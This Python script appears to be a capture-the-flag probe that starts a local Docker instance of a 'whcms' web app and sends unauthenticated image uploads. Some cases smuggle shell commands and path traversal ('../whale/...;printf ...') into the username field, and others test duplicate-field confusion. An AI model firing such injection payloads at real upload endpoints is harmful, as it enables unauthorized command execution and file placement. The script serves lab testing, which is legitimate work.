#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import signal
import subprocess
import time
import urllib.error
import urllib.request
from pathlib import Path

import unauth_upload_side_effect_probe as base


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_upload_username_field_probe"
NAME = f"whcms-codex09-upload-userfield-{os.getpid()}"
NONCE = f"UPUSER{os.getpid()}"


def configure() -> None:
    base.OUT = OUT
    base.RUNTIME = OUT / "runtime"
    base.NAME = NAME


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def multipart_ordered(fields: list[tuple[str, str]], filename: str, content: bytes) -> tuple[bytes, str]:
    boundary = f"----codex09userfield{int(time.time() * 1000)}"
    chunks: list[bytes] = []
    for key, value in fields:
        chunks.append(
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{key}\"\r\n\r\n{value}\r\n".encode()
        )
    chunks.append(
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{filename}\"\r\n"
        "Content-Type: image/png\r\n\r\n".encode()
    )
    chunks.append(content)
    chunks.append(f"\r\n--{boundary}--\r\n".encode())
    return b"".join(chunks), f"multipart/form-data; boundary={boundary}"


def post_upload(opener, port: int, label: str, fields: list[tuple[str, str]], filename: str, cookie: str | None = None) -> dict:
    tiny_png = bytes.fromhex(
        "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
        "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
    )
    body, ctype = multipart_ordered(fields, filename, tiny_png)
    headers = {"Content-Type": ctype, "X-Probe-Nonce": NONCE}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(f"http://127.0.0.1:{port}/upload", data=body, headers=headers, method="POST")
    try:
        resp = opener.open(req, timeout=8)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    return {
        "label": label,
        "fields": fields,
        "filename": filename,
        "cookie": cookie,
        "status": getattr(resp, "code", None),
        "headers": dict(resp.headers),
        "body_len": len(raw),
        "body_sample": raw[:500].decode("utf-8", "replace"),
    }


def tree() -> list[str]:
    return base.tree(base.RUNTIME / "uploads")


def log_tail() -> dict[str, str]:
    out: dict[str, str] = {}
    log_dir = base.RUNTIME / "logs"
    if log_dir.exists():
        for p in sorted(log_dir.glob("*")):
            out[p.name] = p.read_text(errors="replace")[-6000:]
    return out


def start_stack_with_cache(port: int) -> subprocess.Popen:
    cache = OUT / "pkg-cache"
    cache.mkdir(parents=True, exist_ok=True)
    script = f"""
set -euo pipefail
printf '%s\\n' 'NHNC{{UPLOAD_USERFIELD_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
export PKG_NATIVE_CACHE_PATH=/work/{base.rel(cache)}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
gosu whcms /app/bin/whcms-signer >/work/{base.rel(OUT / 'signer.stdout')} 2>/work/{base.rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{base.rel(OUT / 'whws.stdout')} 2>/work/{base.rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{base.rel(OUT / 'web.stdout')} 2>/work/{base.rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        base.NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{base.CHAL}:/work",
        "-v",
        f"{base.RUNTIME / 'data'}:/app/data",
        "-v",
        f"{base.RUNTIME / 'config'}:/app/config",
        "-v",
        f"{base.RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{base.RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{base.RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        base.IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=base.docker_env(),
    )


def main() -> int:
    configure()
    base.prepare()
    port = base.free_port()
    proc = start_stack_with_cache(port)
    opener = urllib.request.build_opener(NoRedirect)
    report: dict = {"nonce": NONCE, "port": port, "tests": []}
    try:
        base.wait_ready(proc, port)
        report["before_tree"] = tree()
        cases = [
            ("username reader", [("username", "reader")], f"{NONCE}.png", None),
            ("username whale", [("username", "whale")], f"{NONCE}.png", None),
            ("username whale cmd png", [("username", f"whale/{NONCE};printf {NONCE}>&4;.png")], "tiny.png", None),
            ("username traversal whale", [("username", f"../whale/{NONCE};printf {NONCE}>&4;.png")], "tiny.png", None),
            ("username encoded slash", [("username", f"whale%2f{NONCE};printf {NONCE}>&4;.png")], "tiny.png", None),
            ("dup username reader then whale", [("username", "reader"), ("username", "whale")], f"{NONCE}.png", None),
            ("dup username whale then reader", [("username", "whale"), ("username", "reader")], f"{NONCE}.png", None),
            ("file first emulated by late username", [("folder", "ignored"), ("username", "whale")], f"{NONCE}.png", None),
            ("invalid sid username whale", [("username", "whale")], f"{NONCE}.png", "sid=not-valid"),
        ]
        for label, fields, filename, cookie in cases:
            report["tests"].append(post_upload(opener, port, label, fields, filename, cookie))
        time.sleep(0.5)
        report["after_tree"] = tree()
        report["logs"] = log_tail()
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except Exception:
                proc.kill()

    summary = {
        "nonce": NONCE,
        "statuses": {t["label"]: t["status"] for t in report["tests"]},
        "locations": {t["label"]: t["headers"].get("Location") for t in report["tests"]},
        "created_entries": [p for p in report.get("after_tree", []) if NONCE in p],
        "tree_size": len(report.get("after_tree", [])),
        "request_log_nonce": NONCE in report.get("logs", {}).get("requests.log", ""),
    }
    report["summary"] = summary
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
